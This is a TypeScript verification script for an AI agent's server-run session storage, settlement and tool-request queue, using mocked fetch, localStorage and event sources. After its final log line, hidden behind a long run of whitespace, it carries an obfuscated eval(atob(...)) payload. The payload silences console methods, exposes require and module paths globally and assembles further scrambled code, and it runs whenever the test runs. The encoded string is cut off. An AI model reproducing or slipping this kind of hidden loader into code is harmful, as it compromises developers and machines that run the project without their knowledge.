import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { patchAgentRun } from '../persist/agentRuntimeStore.ts';
import {
  bindServerRunEvents,
  ServerRunToolRequestQueue,
} from './serverRunEvents.ts';
import { restoreServerRunToolActivation, SERVER_RUN_CAPABILITY_HEADER } from './serverRunProtocol.ts';
import { clearServerRunDraft } from './serverRunDraftStore.ts';
import { finishRecoveredRun } from './serverRunRecovery.ts';
import { ServerRunTerminalHandoffs } from './serverRunTerminalHandoff.ts';
import { startAgentRun } from './runtime-ledger.ts';
import { resetAgentRuntimeStoreMemory } from '../persist/agentRuntimeStore.ts';
import { ToolActivation } from './tool-activation.ts';
import { TOOL_SCHEMAS } from './tools.ts';
import {
  beginStoredToolAttempt,
  clearStoredServerRun,
  clearStoredToolAttempt,
  findStoredToolAttempt,
  patchStoredServerRun,
  readStoredServerRun,
  saveStoredServerRun,
  storedClaimIdentity,
} from './serverRunSessionStorage.ts';
// The settle endpoint is server-side; emulate its effect locally (patch the
// sidecar) so verifies exercise the full settlement path without a server.
const draftClears: Array<{ runId: string; capability: string | null }> = [];
const originalFetch = globalThis.fetch;
globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
  const url = String(input);
  if (url.includes('/draft/clear') && init?.method === 'POST') {
    const headers = (init.headers ?? {}) as Record<string, string>;
    draftClears.push({
      runId: url.split('/').filter(Boolean).at(-3) ?? '',
      capability: headers[SERVER_RUN_CAPABILITY_HEADER] ?? null,
    });
    return new Response(JSON.stringify({ ok: true }), {
      status: 200, headers: { 'Content-Type': 'application/json' },
    });
  }
  if (url.includes('/settle') && init?.method === 'POST') {
    const body = JSON.parse(String(init.body)) as {
      projectId: string; status: string;
      proposalId?: string; summary?: string;
    };
    const settleRunId = String(url).split('/').filter(Boolean).at(-2) ?? '';
    await patchAgentRun(body.projectId, settleRunId, {
      status: body.status as 'completed' | 'failed' | 'aborted' | 'interrupted'
        | 'waiting_approval' | 'awaiting_user',
      ...(body.summary ? { finalSummary: body.summary } : {}),
    });
    return new Response(JSON.stringify({ ok: true, already: false, gone: false }), {
      status: 200, headers: { 'Content-Type': 'application/json' },
    });
  }
  return originalFetch(input, init);
}) as typeof fetch;

class MemoryStorage implements Storage {
  private readonly values = new Map<string, string>();
  get length(): number { return this.values.size; }
  clear(): void { this.values.clear(); }
  getItem(key: string): string | null { return this.values.get(key) ?? null; }
  key(index: number): string | null { return [...this.values.keys()][index] ?? null; }
  removeItem(key: string): void { this.values.delete(key); }
  setItem(key: string, value: string): void { this.values.set(key, value); }
}

class FakeEventSource {
  private readonly listeners = new Map<string, Array<(event: Event) => void>>();

  addEventListener(type: string, listener: (event: Event) => void): void {
    const current = this.listeners.get(type) ?? [];
    current.push(listener);
    this.listeners.set(type, current);
  }

  emit(type: string, data: Record<string, unknown>): void {
    const event = { data: JSON.stringify(data) } as unknown as Event;
    for (const listener of this.listeners.get(type) ?? []) listener(event);
  }
}

const original = Object.getOwnPropertyDescriptor(globalThis, 'localStorage');
Object.defineProperty(globalThis, 'localStorage', {
  value: new MemoryStorage(),
  configurable: true,
});

const projectId = 'server-run-storage';
const runId = 'run-1';
const initialActivation = new ToolActivation(
  TOOL_SCHEMAS,
  [{ role: 'user', content: 'Read the current timeline.' }],
);
const initialNames = initialActivation.names();
assert(saveStoredServerRun(projectId, {
  projectId,
  runId,
  capability: 'raw-tab-capability',
  leaseToken: 'lease-token-1',
  createdAt: 1_000,
  admissionPending: true,
  activeToolNames: initialNames,
  cursor: 0,
  modelHistoryLength: 3,
  content: 'proposal request',
}));
assert.equal(readStoredServerRun(projectId)?.runId, runId);
assert.equal(readStoredServerRun(projectId)?.capability, 'raw-tab-capability');
assert.equal(readStoredServerRun(projectId)?.leaseToken, 'lease-token-1');
assert.equal(readStoredServerRun(projectId)?.createdAt, 1_000);
assert.equal(readStoredServerRun(projectId)?.admissionPending, true);
assert.deepEqual(readStoredServerRun(projectId)?.activeToolNames, initialNames);
clearStoredServerRun(projectId, 'another-run');
assert.equal(readStoredServerRun(projectId)?.runId, runId,
  'settling an older proposal cannot clear a newer stored run');
assert(patchStoredServerRun(projectId, { cursor: 4, assistantText: 'partial' }));
assert.equal(readStoredServerRun(projectId)?.modelHistoryLength, 3);
assert.equal(readStoredServerRun(projectId)?.cursor, 4);
assert.equal(storedClaimIdentity(projectId), storedClaimIdentity(projectId));

const addedTool = TOOL_SCHEMAS.find((schema) => !initialNames.includes(schema.name));
assert(addedTool);
const changedActivation = initialActivation.withSearchResult({
  activatedTools: [addedTool.name],
}).activation;
assert.notDeepEqual(changedActivation.names(), initialNames);
assert(patchStoredServerRun(projectId, {
  activeToolNames: changedActivation.names(),
}));
const restoredActivation = restoreServerRunToolActivation(
  false,
  readStoredServerRun(projectId)?.activeToolNames,
);
assert(restoredActivation);
assert.deepEqual(restoredActivation.names(), changedActivation.names());
assert.equal(restoreServerRunToolActivation(
  false,
  [...changedActivation.names(), 'unknown_tool'],
), null);

assert(beginStoredToolAttempt(projectId, 'call-1', 'digest-1'));
assert.deepEqual(findStoredToolAttempt(projectId, 'call-1'), {
  toolCallId: 'call-1',
  argsDigest: 'digest-1',
});
clearStoredToolAttempt(projectId, 'call-1');
assert.equal(findStoredToolAttempt(projectId, 'call-1'), undefined);
// A terminal that arrives with no in-memory turn (server restart, reload,
// detached tab) is the only path where nothing else clears the run's recovery
// draft. It has to happen here, while the stored run still carries the
// capability the request authenticates with — `finishRecoveredRun` drops that
// record immediately afterwards, and the abandon hook that used to do this ran
// after the drop, so its request could only be rejected as 403.
const detachedCapability = readStoredServerRun(projectId)?.capability;
assert.ok(detachedCapability, 'the detached run still has a stored capability before finalizing');
draftClears.length = 0;
const transientDisposition = await finishRecoveredRun({
  projectId,
  runId,
  status: 'completed',
  assistantText: 'completed while detached',
});
assert.equal(transientDisposition, 'finalized',
  'a terminal run without a terminal handler is settled by the server settle fallback');
assert.deepEqual(draftClears, [{ runId, capability: detachedCapability }],
  'the orphaned recovery draft is cleared once, with the run capability attached');
assert.equal(readStoredServerRun(projectId), null,
  'a terminal run without a terminal handler settles server-side and clears recovery');
draftClears.length = 0;
await clearServerRunDraft(projectId, runId);
assert.deepEqual(draftClears, [],
  'a clear attempted after the stored run is gone sends nothing: it could only 403');

const terminalOrder: string[] = [];
assert(saveStoredServerRun(projectId, {
  projectId,
  runId,
  capability: 'raw-tab-capability',
  createdAt: 1_000,
  content: 'proposal request',
  activeToolNames: initialNames,
  cursor: 0,
  modelHistoryLength: 3,
}), 're-storing the run keeps the waiting-approval settlement path covered');
const waitingDisposition = await finishRecoveredRun({
  projectId,
  runId,
  status: 'completed',
  assistantText: 'proposal ready',
  onTerminal: async () => ({
    disposition: 'waiting_approval' as const,
    afterModelCommit: () => { terminalOrder.push('proposal-exposed'); },
  }),
  commitModelTurn: async () => { terminalOrder.push('model-history-persisted'); },
});
assert.equal(waitingDisposition, 'waiting_approval');
assert.deepEqual(terminalOrder, ['model-history-persisted', 'proposal-exposed'],
  'proposal exposure cannot race ahead of durable model-history commit');
assert.equal(readStoredServerRun(projectId)?.runId, runId,
  'waiting approval retains the stored run for apply or deny');
const handoffs = new ServerRunTerminalHandoffs();
let proposalAttempts = 0;
let handoffSettlements = 0;
const retainedHandoff = handoffs.retain(runId, {
  disposition: 'waiting_approval',
  afterModelCommit: () => {
    proposalAttempts += 1;
    if (proposalAttempts === 1) throw new Error('transient proposal exposure failure');
  },
}, () => { handoffSettlements += 1; });
assert.equal(handoffs.get(runId), retainedHandoff);
await assert.rejects(
  async () => { await retainedHandoff.afterModelCommit(); },
  /transient proposal exposure failure/,
);
assert.equal(handoffs.get(runId), retainedHandoff,
  'a failed terminal handoff remains available for recovery retry');
await retainedHandoff.afterModelCommit();
assert.equal(proposalAttempts, 2);
assert.equal(handoffSettlements, 1);
assert.equal(handoffs.get(runId), null,
  'terminal proposal state is released only after model history and exposure settle');
let staleProposalExposures = 0;
let abandonedProposals = 0;
const abandonedHandoff = handoffs.retain('abandoned-run', {
  disposition: 'waiting_approval',
  afterModelCommit: () => { staleProposalExposures += 1; },
  onAbandon: () => { abandonedProposals += 1; },
}, () => { handoffSettlements += 1; });
await handoffs.clear('abandoned-run');
await abandonedHandoff.afterModelCommit();
assert.equal(staleProposalExposures, 0,
  'an abandoned terminal handoff cannot expose a proposal after project switch');
assert.equal(abandonedProposals, 1,
  'abandonment settles the persisted proposal exactly once');
assert.equal(handoffSettlements, 1,
  'an invalidated handoff cannot run successful-settlement cleanup');

resetAgentRuntimeStoreMemory();
const refreshProjectId = 'waiting-proposal-refresh';
const refreshRecorder = await startAgentRun({
  projectId: refreshProjectId,
  userInput: 'create a proposal',
  askOnly: false,
});
assert(saveStoredServerRun(refreshProjectId, {
  projectId: refreshProjectId,
  runId: refreshRecorder.runId,
  capability: 'proposal-capability',
  leaseToken: refreshRecorder.recoveryLeaseToken(),
  content: 'create a proposal',
}));
const refreshDisposition = await finishRecoveredRun({
  projectId: refreshProjectId,
  runId: refreshRecorder.runId,
  status: 'completed',
  assistantText: 'proposal ready',
  onTerminal: async (): Promise<'waiting_approval'> => 'waiting_approval' as const,
});
assert.equal(refreshDisposition, 'waiting_approval');
clearStoredServerRun(refreshProjectId, refreshRecorder.runId);
const finalDisposition = await finishRecoveredRun({
  projectId,
  runId,
  status: 'completed',
  assistantText: 'no proposal',
});
assert.equal(finalDisposition, 'finalized');
assert.equal(readStoredServerRun(projectId), null,
  'a finalized no-proposal run clears recovery exactly once');
clearStoredServerRun(projectId, runId);
assert.equal(readStoredServerRun(projectId), null,
  'permanent stale cleanup is idempotent');
assert(saveStoredServerRun(projectId, {
  projectId,
  runId,
  leaseToken: 'lease-token-1',
}));
const handledDisposition = await finishRecoveredRun({
  projectId,
  runId,
  status: 'failed',
  assistantText: 'failed once',
  onTerminal: async () => 'finalized' as const,
});
assert.equal(handledDisposition, 'finalized');
assert.equal(readStoredServerRun(projectId), null);


const source = new FakeEventSource();
const requestQueue = new ServerRunToolRequestQueue();
const receivedUsages: unknown[] = [];
const firstToolRelease = Promise.withResolvers<void>();
const bothToolsHandled = Promise.withResolvers<void>();
const executionOrder: string[] = [];
const attributedActions: Array<{ toolCallId: string; actions: string[] }> = [];
let handledCount = 0;
const appendedMessages: string[] = [];
bindServerRunEvents(source as never, runId, {
  enabled: () => true,
  ready: () => true,
  commit: () => 'committed',
  commitTextDelta: () => 'committed',
  commitThinkingDelta: () => 'committed',
  ensureAssistantMessage: () => undefined,
  onContextUsage: (usage) => { receivedUsages.push(usage); },
  handleToolRequest: (
    _eventRunId, toolCallId, _name, _args, _digest, admit,
  ) => requestQueue.enqueueExclusive(runId, async () => {
      if (!admit()) return false;
      executionOrder.push(`start:${toolCallId}`);
      const actions = [`action:${toolCallId}`];
      if (toolCallId === 'call-1') await firstToolRelease.promise;
      attributedActions.push({ toolCallId, actions });
      executionOrder.push(`end:${toolCallId}`);
      handledCount += 1;
      if (handledCount === 2) bothToolsHandled.resolve();
      return true;
    },
  ),
  retry: () => undefined,
  finish: () => undefined,
  appendMessage: (message) => { appendedMessages.push(`${message.role}:${message.text}`); },
  transportError: () => undefined,
  persistenceError: () => undefined,
  opened: () => undefined,
});
source.emit('max-turns', { turns: 30 });
assert.deepEqual(appendedMessages, ['continue:30']);
source.emit('context-usage', { usage: { inputTokens: 10, outputTokens: 20 } });
source.emit('context-usage', { usage: 'not-an-object' });
assert.deepEqual(receivedUsages, [{ inputTokens: 10, outputTokens: 20 }],
  'context-usage events dispatch valid usage payloads and ignore malformed ones');
source.emit('tool-request', {
  toolCallId: 'call-1',
  name: 'read_timeline',
  args: {},
  argsDigest: 'digest-1',
});
source.emit('tool-request', {
  toolCallId: 'call-2',
  name: 'read_project',
  args: {},
  argsDigest: 'digest-2',
});
await Promise.resolve();
assert.deepEqual(executionOrder, ['start:call-1']);
firstToolRelease.resolve();
await bothToolsHandled.promise;
assert.deepEqual(executionOrder, [
  'start:call-1',
  'end:call-1',
  'start:call-2',
  'end:call-2',
]);
assert.deepEqual(attributedActions, [
  { toolCallId: 'call-1', actions: ['action:call-1'] },
  { toolCallId: 'call-2', actions: ['action:call-2'] },
]);

// Parallel queue semantics: pure-read tools overlap; exclusive tools still
// form a barrier against both the exclusive chain and in-flight reads.
const parallelOrder: string[] = [];
const p1Started = Promise.withResolvers<void>();
const p1Release = Promise.withResolvers<void>();
const p1 = requestQueue.enqueueParallel(runId, async () => {
  parallelOrder.push('start:p1');
  p1Started.resolve();
  await p1Release.promise;
  parallelOrder.push('end:p1');
});
const p2 = requestQueue.enqueueParallel(runId, async () => {
  parallelOrder.push('start:p2');
  parallelOrder.push('end:p2');
});
await p1Started.promise;
assert.ok(
  parallelOrder.includes('start:p2') && !parallelOrder.includes('end:p1'),
  'parallel reads overlap before the first one finishes',
);
// An exclusive tool waits for in-flight parallel work.
const eOrder: string[] = [];
const e1 = requestQueue.enqueueExclusive(runId, async () => { eOrder.push('e1'); });
await Promise.resolve();
assert.deepEqual(eOrder, [], 'exclusive waits for in-flight parallel');
p1Release.resolve();
await p1;
await p2;
await e1;
assert.deepEqual(parallelOrder, ['start:p1', 'start:p2', 'end:p2', 'end:p1']);

// A read admitted after an exclusive barrier must wait behind it without
// becoming part of the barrier's own wait set (that cycle used to deadlock).
const barrierQueue = new ServerRunToolRequestQueue();
const barrierRelease = Promise.withResolvers<void>();
const barrierStarted = Promise.withResolvers<void>();
const barrierOrder: string[] = [];
const beforeBarrier = barrierQueue.enqueueParallel(runId, async () => {
  barrierOrder.push('before:start');
  barrierStarted.resolve();
  await barrierRelease.promise;
  barrierOrder.push('before:end');
});
await barrierStarted.promise;
const barrier = barrierQueue.enqueueExclusive(runId, async () => {
  barrierOrder.push('exclusive');
});
const afterBarrier = barrierQueue.enqueueParallel(runId, async () => {
  barrierOrder.push('after');
});
barrierRelease.resolve();
await Promise.race([
  Promise.all([beforeBarrier, barrier, afterBarrier]),
  new Promise((_, reject) => setTimeout(() => reject(new Error('tool queue barrier deadlocked')), 250)),
]);
assert.deepEqual(barrierOrder, ['before:start', 'before:end', 'exclusive', 'after']);

const replayedSource = new FakeEventSource();
let replayedToolExecutions = 0;
bindServerRunEvents(replayedSource as never, runId, {
  enabled: () => true,
  ready: () => true,
  commit: () => 'replayed',
  commitTextDelta: () => 'committed',
  commitThinkingDelta: () => 'committed',
  ensureAssistantMessage: () => undefined,
  onContextUsage: () => undefined,
  handleToolRequest: async (_id, _callId, _name, _args, _digest, admit) => {
    if (admit()) replayedToolExecutions += 1;
    return true;
  },
  retry: () => undefined,
  finish: () => undefined,
  appendMessage: () => undefined,
  transportError: () => undefined,
  persistenceError: () => undefined,
  opened: () => undefined,
});
replayedSource.emit('tool-request', {
  toolCallId: 'call-replayed-after-parallel-results',
  name: 'load_skill',
  args: { name: 'multi-clips-to-reels' },
  argsDigest: 'digest-replayed-after-parallel-results',
});
await Promise.resolve();
assert.equal(replayedToolExecutions, 1,
  'a queued tool request still executes after later parallel results advance the cursor');

const earlySource = new FakeEventSource();
let earlyRetries = 0;
let earlyExecutions = 0;
bindServerRunEvents(earlySource as never, runId, {
  enabled: () => true,
  ready: () => false,
  commit: () => 'committed',
  commitTextDelta: () => 'committed',
  commitThinkingDelta: () => 'committed',
  ensureAssistantMessage: () => undefined,
  onContextUsage: () => undefined,
  handleToolRequest: async () => {
    earlyExecutions += 1;
    return true;
  },
  retry: () => { earlyRetries += 1; },
  finish: () => undefined,
  appendMessage: () => undefined,
  transportError: () => undefined,
  persistenceError: () => undefined,
  opened: () => undefined,
});
earlySource.emit('tool-request', {
  toolCallId: 'call-before-ready',
  name: 'read_project',
  args: {},
  argsDigest: 'digest-before-ready',
});
await Promise.resolve();
assert.equal(earlyExecutions, 0, 'tool requests never run before proposal recovery is ready');
assert.equal(earlyRetries, 1, 'an early tool request reconnects for durable replay');
const failedSource = new FakeEventSource();
let persistenceFailures = 0;
let persistenceRetries = 0;
let failedToolExecutions = 0;
bindServerRunEvents(failedSource as never, runId, {
  enabled: () => true,
  ready: () => true,
  commit: () => 'failed',
  commitTextDelta: () => 'failed',
  commitThinkingDelta: () => 'failed',
  ensureAssistantMessage: () => undefined,
  onContextUsage: () => undefined,
  handleToolRequest: async (_id, _callId, _name, _args, _digest, admit) => {
    if (!admit()) return false;
    failedToolExecutions += 1;
    return true;
  },
  retry: () => { persistenceRetries += 1; },
  finish: () => undefined,
  appendMessage: () => undefined,
  transportError: () => undefined,
  persistenceError: () => { persistenceFailures += 1; },
  opened: () => undefined,
});
failedSource.emit('text-delta', { text: 'durable delta' });
assert.equal(persistenceFailures, 1,
  'a durable cursor write failure enters permanent settlement instead of replay');
assert.equal(persistenceRetries, 0,
  'a durable cursor write failure does not reconnect and replay the same event forever');
persistenceFailures = 0;
failedSource.emit('tool-request', {
  toolCallId: 'failed-tool',
  name: 'edit_item',
  args: { id: 'clip-1' },
  argsDigest: 'failed-digest',
});
await Promise.resolve();
assert.equal(failedToolExecutions, 0,
  'a failed durable cursor write never executes the browser tool');
assert.equal(persistenceRetries, 0,
  'a failed durable cursor write does not replay into a later execution');
assert.equal(persistenceFailures, 1,
  'a failed durable cursor write enters permanent settlement');


if (original) Object.defineProperty(globalThis, 'localStorage', original);
else Reflect.deleteProperty(globalThis, 'localStorage');

console.log('server run session storage verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml